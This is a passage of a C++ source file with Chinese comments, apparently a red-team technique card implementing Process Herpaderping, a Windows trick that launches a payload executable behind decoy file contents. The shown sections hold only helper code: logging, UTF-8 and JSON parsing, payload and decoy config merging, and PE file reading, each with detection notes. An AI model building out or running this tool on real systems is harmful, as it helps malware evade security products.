// 结束对象并补换行，写 stderr 后立即刷新，重定向时实时落盘。
    line += "}\n"; std::fwrite(line.data(), 1, line.size(), stderr); std::fflush(stderr);
}
// err_code：拼接「短码: 详情」形式的 err 字段；不校验短码是否在 D02 表中，由调用方传入合法短码。
std::string err_code(const char* code, const std::string& detail) { return std::string(code) + ": " + detail; }
// hex64：把 64 位无符号值格式化为小写 0x 十六进制文本，用于基址、RVA、NTSTATUS 与 FNV-1a 校验值。
std::string hex64(uint64_t v) {
    char b[24]; std::snprintf(b, sizeof(b), "0x%llx", static_cast<unsigned long long>(v)); return b;
}
// win_err：把 Win32 错误码格式化为 win32=<十进制>，保留原始值便于排查，不调用 FormatMessage 以避免本地化差异。
std::string win_err(DWORD e) { return "win32=" + std::to_string(e); }
// nt_err：把 NTSTATUS 符号扩展为 uint64_t 后按 64 位十六进制记录（如 0xffffffffc0000022），仅用于展示不改变 rc 归类。
std::string nt_err(NTSTATUS s) { return "ntstatus=" + hex64(static_cast<uint64_t>(s)); }
// nt_rc：把失败 NTSTATUS 归类为退出码，STATUS_ACCESS_DENIED/STATUS_INVALID_HANDLE 归 4（E_PERM），其余归 2（E_INTERNAL）。
int nt_rc(NTSTATUS s) { return (s == kAccessDenied || s == kInvalidHandle) ? 4 : 2; } // E_PERM : E_INTERNAL
```
条件：见卡头前提；本段另需 stderr 可写，被重定向时由调用方把日志文件放在仅当前用户可读写的隔离目录，测试后删除。
检测/噪声：日志为本程序自产记录，不是系统遥测；重定向到文件时文件创建与写入由调用方 shell 触发，日志只含路径、元信息、基址、错误码与字节数，不写 PE/诱饵完整内容与凭据。

### 3. UTF-8 校验与 UTF-16 转换

本段提供 append_utf8 与 utf8_to_wide：前者把 JSON 解析器 \uXXXX 解码得到的码点编码回 UTF-8，后者校验 UTF-8 并转换为 Win32 宽字符 API 所需的 UTF-16，同时拒绝过长编码、超范围码点与孤立代理项。任一非法序列都返回 false，调用方按 JSON 语法错误（E_JSON，退出 3）或路径参数错误（E_ARG，退出 1）处理。

```cpp
// ProcessHerpaderping.cpp 第 3/16 段：UTF-8 校验与 UTF-16 转换
// ---------- UTF-8 校验与转 UTF-16（Win32 宽字符路径需要） ----------
// append_utf8：把单个 Unicode 码点按 UTF-8 规则追加到字符串，输入输出引用 o 与码点 cp；
// 调用方保证 cp 在 0..0x10FFFF 且不在代理区（由 JsonParser 的 \u 解码逻辑约束），按码点范围选 1/2/3/4 字节模板，无返回值。
void append_utf8(std::string& o, unsigned int cp) {
// 1 字节：0x00..0x7F 原样写入。
    if (cp <= 0x7F) o.push_back(static_cast<char>(cp));
// 2 字节：0xC0 起始位加高 5 位，余下 6 位放入 0x80 续字节。
    else if (cp <= 0x7FF) { o += static_cast<char>(0xC0 | (cp >> 6)); o += static_cast<char>(0x80 | (cp & 0x3F)); }
// 3 字节：0xE0 起始位，余下 12 位分摊到两个 0x80 续字节。
    else if (cp <= 0xFFFF) { o += static_cast<char>(0xE0 | (cp >> 12)); o += static_cast<char>(0x80 | ((cp >> 6) & 0x3F)); o += static_cast<char>(0x80 | (cp & 0x3F)); }
// 4 字节：0xF0 起始位加三个 0x80 续字节，覆盖 U+10000 以上补充平面码点。
    else { o += static_cast<char>(0xF0 | (cp >> 18)); o += static_cast<char>(0x80 | ((cp >> 12) & 0x3F)); o += static_cast<char>(0x80 | ((cp >> 6) & 0x3F)); o += static_cast<char>(0x80 | (cp & 0x3F)); }
}
// utf8_to_wide：完整校验输入是否为合法 UTF-8 并转换为 UTF-16（Windows wchar_t 为 16 位）；输入 in、输出 out 被重写。
// 返回 true 表示全部字节合法并完成转换；返回 false 表示遇到非法首字节、截断序列、非法续字节、过长编码、超范围码点或孤立代理项，
// 此时 out 可能已写入前缀，调用方必须丢弃并按 E_JSON（配置）或 E_ARG（路径）失败。
bool utf8_to_wide(const std::string& in, std::wstring& out) {
// 清空输出并从首字节开始逐码点扫描。
    out.clear(); size_t i = 0;
    while (i < in.size()) {
// 读取首字节并初始化码点 cp 与所需字节数 need。
        unsigned char c = static_cast<unsigned char>(in[i]); unsigned int cp = 0; size_t need = 0;
// 按首字节前缀判断 1..4 字节序列，取出低 5/4/3 位作为码点初值。
        if (c < 0x80) { cp = c; need = 1; }
        else if ((c & 0xE0) == 0xC0) { cp = c & 0x1Fu; need = 2; }
        else if ((c & 0xF0) == 0xE0) { cp = c & 0x0Fu; need = 3; }
        else if ((c & 0xF8) == 0xF0) { cp = c & 0x07u; need = 4; }
// 孤立续字节 10xxxxxx 与 0xF8+ 前缀非法。
        else return false;
// 剩余字节不足 need：截断序列非法。
        if (i + need > in.size()) return false;
// 逐个续字节校验必须为 10xxxxxx，并把低 6 位并入码点。
        for (size_t k = 1; k < need; ++k) {
            unsigned char cc = static_cast<unsigned char>(in[i + k]);
            if ((cc & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (cc & 0x3Fu);
        }
// 合法性检查：拒绝过长编码（overlong）、超过 U+10FFFF 与 UTF-16 代理区码点。
        if ((need == 2 && cp < 0x80) || (need == 3 && cp < 0x800) ||
            (need == 4 && cp < 0x10000) || cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
// 按码点范围写入：BMP 直接存一个 wchar_t，补充平面减去 0x10000 后拆成高低代理对。
        if (cp <= 0xFFFF) out.push_back(static_cast<wchar_t>(cp));
        else { cp -= 0x10000; out.push_back(static_cast<wchar_t>(0xD800 + (cp >> 10))); out.push_back(static_cast<wchar_t>(0xDC00 + (cp & 0x3FF))); }
// 前移一个码点占用的字节数，继续扫描。
        i += need;
    }
// 全部字节合法，返回 true。
    return true;
}
```
条件：见卡头前提；本段为纯内存计算，无额外系统前提。
检测/噪声：无独立行为，随配置合并与命令行解析、自检/主流程触发；不产生文件、进程或网络事件。

### 4. 最小严格 JSON 对象解析器：框架、顶层对象与词法工具

本段定义 JsonVal/JsonDoc 与 JsonParser 的顶层解析流程及 fail/ws/eat/hex4 词法工具：只依赖标准库的 RFC 8259 子集解析器把配置文本解析成字段表，只解码字符串值，数字/布尔/null/对象/数组仅做语法校验并留给 merge_config 判类型。输入是已通过 UTF-8 与 BOM 检查的配置文本，输出是 JsonDoc（含 bad/why/dup）；顶层非对象、语法错误、尾随内容、重复键或嵌套超限都由 read_config 统一归 E_JSON 退出 3。

```cpp
// ProcessHerpaderping.cpp 第 4/16 段：最小严格 JSON 对象解析器：框架、顶层对象与词法工具
// ---------- 最小严格 JSON 对象解析器（RFC 8259，仅标准库） ----------
// JsonVal：JSON 对象中单个字段值的精简表示；当前配置只接受字符串字段，
// str=true 表示值是字符串且 text 保存解码后的 UTF-8 文本，非字符串值仅语法校验通过，供 merge_config 判类型不符（E_VERIFY）。
struct JsonVal { bool str = false; std::string text; };
// JsonDoc：解析结果；f 为按字典序的字段表，dup 标记重复键，bad 标记语法错误，why 保存首个人类可读原因，
// 任一错误都由 read_config 归 E_JSON(3)。
struct JsonDoc { std::map<std::string, JsonVal> f; bool dup = false, bad = false; std::string why; };
// JsonParser：单遍递归下降的 RFC 8259 子集解析器，只处理顶层对象及其字段值，不构造 DOM 树；
// 构造时传入完整 JSON 文本引用，parse() 返回 JsonDoc；嵌套计数上限 32，数值只做词法校验不转数值。
class JsonParser {
public:
// 构造函数：保存待解析文本的引用，不复制内容，调用期间 text 必须保持有效。
    explicit JsonParser(const std::string& s) : s_(s) {}
// parse：解析顶层 JSON 对象并返回 JsonDoc；成功时 doc.bad=false 且 f 为字段表，
// 顶层非对象、语法错误、尾随内容写入 bad/why，重复键置 dup=true；失败由调用方 read_config 返回退出码 3。
    JsonDoc parse() {
// 跳过对象前的空白字符。
        JsonDoc d; ws();
// 顶层必须是 {，其他类型直接拒绝。
        if (!eat('{')) return fail(d, "top-level must be an object");
// 空对象 {} 直接合法返回。
        ws(); if (eat('}')) return d;
        for (;;) {
// 循环读取每个键；键必须是字符串，随后必须是冒号。
            ws(); std::string k; if (!str(k)) return fail(d, "invalid object key");
            ws(); if (!eat(':')) return fail(d, "missing colon");
// 解析并校验字段值。
            ws(); JsonVal v; if (!val(v)) return fail(d, "invalid value");
// 重复键标记 dup，按 E_JSON 拒绝。
            if (d.f.count(k)) d.dup = true; // 重复键按 E_JSON 拒绝
// 写入字段表并跳过值后的空白。
            d.f[k] = v; ws();
// 遇到右花括号结束对象。
            if (eat('}')) break;
// 既非逗号也非右花括号即非法。
            if (!eat(',')) return fail(d, "expected comma or closing brace");
        }
// 对象结束后只允许空白，其余视为尾随内容。
        ws(); if (p_ != s_.size()) return fail(d, "trailing content");
// 返回解析结果。
        return d;
    }
private:
// fail：记录首个语法错误原因到 JsonDoc 并标记 bad=true，返回 doc 引用便于直接 return。
    static JsonDoc& fail(JsonDoc& d, const char* w) { d.bad = true; d.why = w; return d; }
// ws：跳过 JSON 允许的四种空白（空格、制表、回车、换行），不修改其他字符。
    void ws() { while (p_ < s_.size() && (s_[p_] == ' ' || s_[p_] == '\t' || s_[p_] == '\r' || s_[p_] == '\n')) ++p_; }
// eat：当前位置字符等于 c 则前移一位并返回 true，否则返回 false 且不改变位置。
    bool eat(char c) { if (p_ < s_.size() && s_[p_] == c) { ++p_; return true; } return false; }
// hex4：从当前位置读取 4 位十六进制数字写入 v；不足 4 位或遇非十六进制字符返回 false。
    bool hex4(unsigned int& v) {
// 剩余字节不足 4 位直接失败；成功时清零 v 以便逐位拼入。
        if (p_ + 4 > s_.size()) return false; v = 0;
        for (int k = 0; k < 4; ++k) {
// 逐位转换 0-9/a-f/A-F，非法值用哨兵 0xFFFFu 判失败；每次左移 4 位拼入码元。
            char c = s_[p_++]; unsigned int d = (c >= '0' && c <= '9') ? static_cast<unsigned>(c - '0') :
                (c >= 'a' && c <= 'f') ? static_cast<unsigned>(c - 'a' + 10) :
                (c >= 'A' && c <= 'F') ? static_cast<unsigned>(c - 'A' + 10) : 0xFFFFu;
            if (d == 0xFFFFu) return false; v = (v << 4) | d;
        }
// 4 位读取成功，返回 true。
        return true;
    }
```
条件：见卡头前提；本段另需输入文本已由 read_config 限制在 1 MiB 内且为合法 UTF-8 无 BOM。
检测/噪声：无独立行为，随配置合并与命令行解析触发；内存解析不产生文件或进程事件。

### 5. 最小严格 JSON 对象解析器：字符串、嵌套与值校验

本段实现 JsonParser 的 str/nest/val 三个核心方法：str 解码转义序列并把 \uD800..\uDBFF 与 \uDC00..\uDFFF 代理对合并为补充平面码点，nest 以字符串感知方式跳过嵌套对象/数组且深度上限 32，val 按首字符分派字符串/对象/数组/数字/字面量校验。输入仍是构造时保存的文本，输出写入 JsonVal 或直接决定 JsonDoc 的成败；未闭合、未转义控制字符、非法转义或孤立代理项都返回 false，由 parse 标记为 invalid value。

```cpp
// ProcessHerpaderping.cpp 第 5/16 段：最小严格 JSON 对象解析器：字符串、嵌套与值校验
// str：解析一个 JSON 字符串（当前位置应为双引号），解码转义序列后写入 out；
// 返回 true 表示遇到闭合引号并成功；未闭合、未转义控制字符、非法转义、孤立代理项或缺失低位代理返回 false。
    bool str(std::string& out) {
// 起始必须是双引号；随后清空输出。
        if (!eat('"')) return false; out.clear();
        while (p_ < s_.size()) {
// 逐字节扫描到闭合引号或文本耗尽，取当前字节并前移。
            unsigned char c = static_cast<unsigned char>(s_[p_++]);
// 未转义的引号结束字符串。
            if (c == '"') return true;
// 未转义的 C0 控制字符非法。
            if (c < 0x20) return false; // 未转义控制字符非法
// 普通字节（含 UTF-8 多字节序列）原样写入。
            if (c != '\\') { out.push_back(static_cast<char>(c)); continue; }
// 反斜杠后缺字符即非法；读取转义类型字符。
            if (p_ >= s_.size()) return false;
            char e = s_[p_++];
// 简单转义：引号/反斜杠/斜杠原样写入，b/f/n/r/t 转成对应控制字符。
            if (e == '"' || e == '\\' || e == '/') out.push_back(e);
            else if (e == 'b') out.push_back('\b'); else if (e == 'f') out.push_back('\f');
            else if (e == 'n') out.push_back('\n'); else if (e == 'r') out.push_back('\r');
            else if (e == 't') out.push_back('\t');
// \u 转义：读取 4 位十六进制码元。
            else if (e == 'u') { // UTF-16 代理对转 UTF-8
                unsigned int cp = 0; if (!hex4(cp)) return false;
// 高代理码元 D800..DBFF 必须紧跟 \uDC00..\uDFFF 低位代理，校验前缀与范围后合并为补充平面码点。
                if (cp >= 0xD800 && cp <= 0xDBFF) {
                    if (p_ + 2 > s_.size() || s_[p_] != '\\' || s_[p_ + 1] != 'u') return false;
                    p_ += 2; unsigned int lo = 0;
                    if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                    cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
// 孤立低代理 DC00..DFFF 非法。
                } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;
// 码点按 UTF-8 规则编码后追加。
                append_utf8(out, cp);
// 未知转义字符非法。
            } else return false;
        }
// 到文本末尾仍未闭合引号，返回 false。
        return false;
    }
// nest：跳过嵌套对象/数组并保持字符串感知；输入期望的起始/结束字符，同类型括号计数上限 32。
// 失败分支：起始字符非对象/数组、嵌套超限、字符串非法或文本结束仍未闭合返回 false。
    bool nest(char o, char c) { // 跳过嵌套对象/数组（保持字符串感知）
// 仅接受 { 或 [ 作为起始符。
        if (o != '{' && o != '[') return false;
// 深度计数从 1 开始；遇字符串回退一位交给 str()，避免字符串内括号干扰；
// 同类型起始符加深、结束符减层；只有完全闭合（level==0）才成功。
        int level = 1;
        while (p_ < s_.size() && level > 0) {
            char ch = s_[p_++];
            if (ch == '"') { --p_; std::string dummy; if (!str(dummy)) return false; }
            else if (ch == o) { if (++level > 32) return false; }
            else if (ch == c) --level;
        }
        return level == 0;
    }
// val：解析并校验一个 JSON 值；字符串解码写入 v.text 并置 v.str=true；
// 对象、数组、数字、true/false/null 只做语法校验并返回 true，v.str 保持 false。
    bool val(JsonVal& v) { // 字符串记录值；其余 JSON 值只做词法校验
// 文本已结束则缺少值。
        if (p_ >= s_.size()) return false;
// 按首字符分派：字符串走 str()，对象/数组走 nest() 仅做语法跳过。
        if (s_[p_] == '"') { v.str = true; return str(v.text); }
        if (s_[p_] == '{') return nest('{', '}');
        if (s_[p_] == '[') return nest('[', ']');
// 数字词法：可选负号、整数部分、可选小数部分与可选 e/E 指数，每部分后必须有数字；返回 true 表示词法合法。
        if (s_[p_] == '-' || (s_[p_] >= '0' && s_[p_] <= '9')) {
            if (s_[p_] == '-') ++p_;
            if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;
            while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
            if (p_ < s_.size() && s_[p_] == '.') {
                ++p_; if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;
                while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
            }
            if (p_ < s_.size() && (s_[p_] == 'e' || s_[p_] == 'E')) {
                ++p_; if (p_ < s_.size() && (s_[p_] == '+' || s_[p_] == '-')) ++p_;
                if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;
                while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
            }
            return true;
        }
// 依次前缀匹配 true/false/null，匹配则整体前移并返回 true。
        const char* lits[] = {"true", "false", "null"};
        for (const char* lit : lits) { size_t n = std::strlen(lit); if (s_.compare(p_, n, lit) == 0) { p_ += n; return true; } }
// 以上都不匹配即非法值。
        return false;
    }
// 保存输入文本引用与当前解析位置。
    const std::string& s_; size_t p_ = 0;
};
```
条件：见卡头前提；本段另需输入文本已由 read_config 限制在 1 MiB 内且为合法 UTF-8 无 BOM。
检测/噪声：无独立行为，随配置合并与命令行解析触发；内存解析不产生文件或进程事件。

### 6. 四层配置合并：选项结构、配置读取与命令行解析

本段定义 Options，实现 env_nonempty、read_config 与 parse_cli：按 D02 第 3 节把命令行、CSKF_* 环境变量与 JSON 字段合并到运行选项，解析 --payload/--decoy/--log-level/--config/--wait-ms/--selftest/--help。未知参数、缺值、--wait-ms 越界或非法路径返回 1（E_ARG），配置读取/解析错误返回 3（E_JSON）；显式来源标记决定正式运行是否允许启动。

```cpp
// ProcessHerpaderping.cpp 第 6/16 段：四层配置合并：选项结构、配置读取与命令行解析
// ---------- 配置合并（D02 第 3 节：命令行 > 环境变量 > JSON > 编译宏） ----------
// Options：四层配置合并后的运行选项；默认值取自编译期宏，
// payload_set/decoy_set/log_set 与 config_explicit 记录是否由命令行、CSKF_* 环境变量或 JSON 显式提供，
// wait_ms 仅来自 --wait-ms，selftest/help 对应同名开关；正式运行要求 payload_set 与 decoy_set 同时为 true。
struct Options {
    std::string payload = CSKF_PAYLOAD_PE_DEFAULT, decoy = CSKF_DECOY_FILE_DEFAULT;
    std::string log = CSKF_LOG_LEVEL_DEFAULT, config = CSKF_CONFIG_DEFAULT;
    unsigned int wait_ms = 5000;
    bool payload_set = false, decoy_set = false, log_set = false, config_explicit = false, selftest = false, help = false;
};
// env_nonempty：读取环境变量；输入变量名，返回值为 nullptr 表示未设置或空字符串（空环境变量不覆盖其他层），
// 返回指针指向 CRT 内部存储，只读使用。
const char* env_nonempty(const char* name) { const char* v = std::getenv(name); return (v && *v) ? v : nullptr; }
// read_config：读取并解析 JSON 配置文件；输入 path，输出 JsonDoc 与 ec/err，返回 true 成功。
// 失败分支：文件打不开 ec=1、err 以 E_ARG 开头；空文件/超 1 MiB、BOM、非法 UTF-8、语法错误、尾随内容、顶层非对象或重复键 ec=3、err 以 E_JSON 开头。
bool read_config(const std::string& path, JsonDoc& doc, int& ec, std::string& err) {
// 二进制模式读入，避免换行转换破坏后续字节校验。
    std::ifstream in(path, std::ios::binary);
// 打不开（含显式路径不存在）归 E_ARG。
    if (!in) { ec = 1; err = "E_ARG: explicit config file missing or unreadable"; return false; }
// 一次性读入全部字节；内存不足异常由 main 兜底为 E_INTERNAL。
    std::vector<char> raw((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
// 空文件与超过 1 MiB 的配置拒绝。
    if (raw.empty() || raw.size() > kMaxConfigBytes) { ec = 3; err = "E_JSON: empty or >1 MiB"; return false; }
// 检查 UTF-8 BOM 字节 EF BB BF，带 BOM 归 E_JSON。
    if (raw.size() >= 3 && static_cast<unsigned char>(raw[0]) == 0xEF &&
        static_cast<unsigned char>(raw[1]) == 0xBB && static_cast<unsigned char>(raw[2]) == 0xBF) {
        ec = 3; err = "E_JSON: UTF-8 BOM not allowed"; return false; }
// 转字符串并同时完成 UTF-8 合法性校验与宽字符转换探测。
    std::string text(raw.begin(), raw.end()); std::wstring probe;
// 非法 UTF-8 归 E_JSON。
    if (!utf8_to_wide(text, probe)) { ec = 3; err = "E_JSON: invalid UTF-8"; return false; }
// 解析为顶层对象。
    doc = JsonParser(text).parse();
// 语法错误或重复键均归 E_JSON，重复键原因优先报告。
    if (doc.bad || doc.dup) { ec = 3; err = std::string("E_JSON: ") + (doc.dup ? "duplicate key" : doc.why.c_str()); return false; }
// 配置有效。
    return true;
}
// parse_cli：解析命令行参数并写入 Options；输入 argc/argv 与错误文本引用，返回 true 表示语法与取值合法。
// 未知参数、缺值、--wait-ms 非十进制或越界（100..600000）返回 false，err 写入以 E_ARG 开头的原因。
bool parse_cli(int argc, char** argv, Options& o, std::string& err) {
// 从第一个参数开始扫描。
    for (int i = 1; i < argc; ++i) {
// 复制当前参数，便于比较与错误文本拼接。
        std::string a = argv[i];
// need lambda：读取当前选项的下一个参数到 dst；按引用捕获循环下标 i 与 err，
// 缺值时写 E_ARG 并返回 false，成功时前移 i 使循环跳过已消费的值。
        auto need = [&](std::string& dst) -> bool {
            if (i + 1 >= argc) { err = "E_ARG: missing value for " + a; return false; }
            dst = argv[++i]; return true;
        };
// --help/--selftest 仅置位；其余选项取值并标记显式来源。
        if (a == "--help") o.help = true;
        else if (a == "--selftest") o.selftest = true;
// --payload/--decoy/--log-level/--config 设置对应字段并记录来源，日志级别合法性留待 merge_config 统一校验。
        else if (a == "--payload") { if (!need(o.payload)) return false; o.payload_set = true; }
        else if (a == "--decoy") { if (!need(o.decoy)) return false; o.decoy_set = true; }
        else if (a == "--log-level") { if (!need(o.log)) return false; o.log_set = true; }
        else if (a == "--config") { if (!need(o.config)) return false; o.config_explicit = true; }
// --wait-ms 只接受纯十进制数字。
        else if (a == "--wait-ms") {
            std::string v; if (!need(v)) return false;
// 用 strtoul 转换后检查长度、非数字字符与 100..600000 范围。
            unsigned long n = std::strtoul(v.c_str(), nullptr, 10);
// 拒绝空串、超过 10 位或含非数字字符，以及越界值。
            if (v.empty() || v.size() > 10 || v.find_first_not_of("0123456789") != std::string::npos ||
                n < 100 || n > 600000) { err = "E_ARG: --wait-ms must be 100..600000"; return false; }
// 写入等待毫秒数。
            o.wait_ms = static_cast<unsigned int>(n);
// 其他参数一律按未知参数拒绝。
        } else { err = "E_ARG: unknown argument " + a; return false; }
    }
// 参数全部合法。
    return true;
}
```
条件：见卡头前提；命令行参数或 CSKF_* 环境变量、可选 JSON 配置文件按 D02 优先级提供；--config/CSKF_CONFIG 显式指定的路径必须存在且可读。
检测/噪声：读取环境变量与配置文件属于本机操作，不创建进程或远程线程；未知字段只记一次 config.unknown 计数 WARN，配置值不整体打印。

### 7. 四层配置合并：优先级覆盖、显式来源与路径校验

本段实现 merge_config：先解析命令行，再按「命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏」合并，检查未知字段计数，校验 payload/decoy 的显式来源、路径长度与互异性以及日志级别，最后更新 g_log_level。返回 0 表示成功（含仅 --help），1 表示命令行/路径/级别错误，3 表示 JSON 读取或字段类型不符；配置阶段不创建任何文件或进程。

```cpp
// ProcessHerpaderping.cpp 第 7/16 段：四层配置合并：优先级覆盖、显式来源与路径校验
// merge_config：按 D02 第 3 节合并四层配置并校验，是 main 的第一个调用；输入 argc/argv 与输出 Options、err。
// 返回 0 成功（含仅 --help），1 表示命令行错误、显式输入缺失、路径非法或 log_level 非法，
// 3 表示 JSON 读取/解析失败或字段类型不符；成功时把 log_level 写入全局 g_log_level。
int merge_config(int argc, char** argv, Options& o, std::string& err) {
// 命令行解析失败返回 1。
    if (!parse_cli(argc, argv, o, err)) return 1;
// --help 不继续合并与校验。
    if (o.help) return 0;
// 未显式 --config 时检查 CSKF_CONFIG，非空环境变量作为显式配置路径。
    if (!o.config_explicit && env_nonempty("CSKF_CONFIG")) { o.config = env_nonempty("CSKF_CONFIG"); o.config_explicit = true; }
// 显式路径读取失败按 ec 返回；默认路径仅在文件存在时读取，不存在则跳过文件层。
    JsonDoc doc;
    if (o.config_explicit) { int ec = 0; if (!read_config(o.config, doc, ec, err)) return ec; }
    else if (std::ifstream(o.config, std::ios::binary).good()) { int ec = 0; if (!read_config(o.config, doc, ec, err)) return ec; }
// 未知字段检查：只识别 payload_pe/decoy_file/log_level，其余字段计数但不打印字段名与值。
    int unknown = 0;
    const char* known[] = {"payload_pe", "decoy_file", "log_level"};
    for (const auto& kv : doc.f) {
        bool ok = false; for (const char* k : known) if (kv.first == k) { ok = true; break; }
        if (!ok) ++unknown;
    }
// 计数非零时只输出一次 config.unknown WARN，避免泄露配置内容。
    if (unknown) emit_log("WARN", "config.unknown", 0, "config: " + std::to_string(unknown) + " unknown field(s) ignored");
    // 命令行已是最高优先级；环境变量高于 JSON；宏默认值不算显式配置。
// pick lambda：处理一个字段的覆盖；set 已为 true（命令行已设置）直接保留（最高优先级），
// JSON 字段存在则必须是字符串否则返回 3/E_VERIFY，环境变量非空再覆盖；成功返回 0。
    auto pick = [&](const char* field, const char* env, std::string& dst, bool& set) -> int {
        if (set) return 0;
        auto it = doc.f.find(field);
        if (it != doc.f.end()) {
            if (!it->second.str) { err = std::string("E_VERIFY: JSON field ") + field + " must be a string"; return 3; }
            dst = it->second.text; set = true;
        }
        if (const char* v = env_nonempty(env)) { dst = v; set = true; }
        return 0;
    };
// 依次合并 payload_pe、decoy_file、log_level。
    int ec = pick("payload_pe", "CSKF_PAYLOAD_PE", o.payload, o.payload_set);
    if (!ec) ec = pick("decoy_file", "CSKF_DECOY_FILE", o.decoy, o.decoy_set);
    if (!ec) ec = pick("log_level", "CSKF_LOG_LEVEL", o.log, o.log_set);
// 任一字段类型错误即返回 3。
    if (ec) return ec;
// 正式运行要求 payload 与 decoy 均来自显式来源，编译宏默认值仅为占位符。
    if (!o.payload_set || !o.decoy_set) { err = "E_ARG: payload_pe and decoy_file must be provided via CLI/env/JSON"; return 1; }
// 转 UTF-16 并校验：非空、≤260 字符、UTF-8 合法且两路径不区分大小写不同，否则 E_ARG 退出 1。
    std::wstring w1, w2;
    if (o.payload.empty() || o.decoy.empty() || o.payload.size() > kMaxPathChars ||
        o.decoy.size() > kMaxPathChars || !utf8_to_wide(o.payload, w1) ||
        !utf8_to_wide(o.decoy, w2) || !_wcsicmp(w1.c_str(), w2.c_str())) {
        err = "E_ARG: invalid payload_pe/decoy_file (1..260 UTF-8 chars, distinct)"; return 1; }
// 日志级别必须是 DEBUG/INFO/WARN/ERROR。
    if (level_value(o.log.c_str()) < 0) { err = "E_ARG: invalid log_level"; return 1; }
// 更新全局日志阈值并返回成功。
    g_log_level = level_value(o.log.c_str()); return 0;
}
```
条件：见卡头前提；命令行或 CSKF_* 环境变量、可选 JSON 配置文件按 D02 优先级提供，显式配置路径必须可读。
检测/噪声：读取配置与环境变量属于本机操作；未知字段只记一次 config.unknown WARN，不打印字段名与值；本段不创建进程、不调用 NT API。

### 8. 文件与 PE 辅助：小端读写、对齐、FNV-1a、文件读写

本段提供小端读写 rd16/rd32/rd64、对齐与 2 的幂判断、仅用于本地一致性比对的 FNV-1a 摘要、日志前缀 head_hex，以及 load_file 与 write_all。输入是字节缓冲或文件路径与句柄，输出为解析出的整数、16/64 位摘要或读写结果；load_file 用 ERROR_FILE_INVALID/ERROR_READ_FAULT 区分空文件、超限与短读，write_all 分块写并拒绝异常短写。

```cpp
// ProcessHerpaderping.cpp 第 8/16 段：文件与 PE 辅助：小端读写、对齐、FNV-1a、文件读写
// ---------- 文件读取、校验与本地摘要 ----------
// rd16：按小端从字节缓冲 b 的偏移 o 读取 2 字节无符号整数；调用方已保证 o+2 在范围内，无失败分支。
uint16_t rd16(const std::vector<uint8_t>& b, size_t o) { return static_cast<uint16_t>(b[o]) | (static_cast<uint16_t>(b[o + 1]) << 8); }
// rd32：两次 rd16 拼接成 4 字节小端值，用于 PE 头中的 RVA、大小与对齐字段。
uint32_t rd32(const std::vector<uint8_t>& b, size_t o) { return static_cast<uint32_t>(rd16(b, o)) | (static_cast<uint32_t>(rd16(b, o + 2)) << 16); }
// rd64：两次 rd32 拼接成 8 字节小端值，用于可选头 ImageBase 字段。
uint64_t rd64(const std::vector<uint8_t>& b, size_t o) { return static_cast<uint64_t>(rd32(b, o)) | (static_cast<uint64_t>(rd32(b, o + 4)) << 32); }
// align_up：把 v 向上对齐到 a 的整数倍；a=0 时原样返回避免除零，用于节跨度计算。
uint64_t align_up(uint64_t v, uint64_t a) { return a ? ((v + a - 1) / a) * a : v; }
// is_pow2：判断 v 是否为非零 2 的幂，用于校验 SectionAlignment 与 FileAlignment。
bool is_pow2(uint64_t v) { return v != 0 && (v & (v - 1)) == 0; }
// FNV-1a 64：只用于本地覆写前后逐字节一致性比对，不作为安全摘要或签名证据。
// fnv1a：64 位 FNV-1a，只用于本地覆写前后逐字节一致性比对，不作为安全摘要或签名证据。
uint64_t fnv1a(const std::vector<uint8_t>& b) {
// 以标准偏移基值开始，逐字节异或后乘固定质数。
    uint64_t h = 14695981039346656037ULL; for (uint8_t c : b) { h ^= c; h *= 1099511628211ULL; } return h;
}
// head_hex：把缓冲前 n 字节（默认 8）格式化为小写十六进制文本，仅用于日志中的诱饵前缀，不写完整内容。
std::string head_hex(const std::vector<uint8_t>& b, size_t n = 8) {
// 逐字节 snprintf 到 2 字符缓冲后追加；n 超过缓冲长度时取较小值。
    char buf[3]; std::string o;
    for (size_t i = 0; i < std::min(n, b.size()); ++i) { std::snprintf(buf, sizeof(buf), "%02x", static_cast<unsigned>(b[i])); o += buf; }
    return o;
}
// load_file：把文件全部内容读入字节向量；输入宽字符路径，输出 out 与 Win32 错误码 e。
// 空文件、超过 64 MiB 或查询大小失败记 ERROR_FILE_INVALID，读取失败或短读记 ERROR_READ_FAULT；
// 调用方把失败归 E_NOT_FOUND(1)，不使用部分内容。
bool load_file(const std::wstring& path, std::vector<uint8_t>& out, DWORD& e) {
// 只读打开并共享读；失败时句柄为 INVALID_HANDLE_VALUE。
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
// 打不开时保留 GetLastError 并返回失败。
    if (h == INVALID_HANDLE_VALUE) { e = GetLastError(); return false; }
// 文件大小必须大于 0 且不超过 64 MiB，否则统一错误码并关闭句柄。
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart <= 0 || static_cast<uint64_t>(sz.QuadPart) > kMaxFileBytes) {
        e = ERROR_FILE_INVALID; CloseHandle(h); return false; }
// 按文件长度分配输出缓冲并单次读取（大小已限制在 64 MiB 内）。
    out.resize(static_cast<size_t>(sz.QuadPart)); DWORD got = 0;
    BOOL ok = ReadFile(h, out.data(), static_cast<DWORD>(out.size()), &got, nullptr);
// 失败取 GetLastError、成功置 0，随后关闭句柄。
    e = ok ? 0 : GetLastError(); CloseHandle(h);
// 失败或短读统一标记 ERROR_READ_FAULT，防止使用不完整 PE/诱饵。
    if (!ok || got != out.size()) { e = ERROR_READ_FAULT; return false; }
    return true;
}
// write_all：循环把 data 完整写入句柄 h，处理短写；输入数据、输出错误码 e，全部写完返回 true。
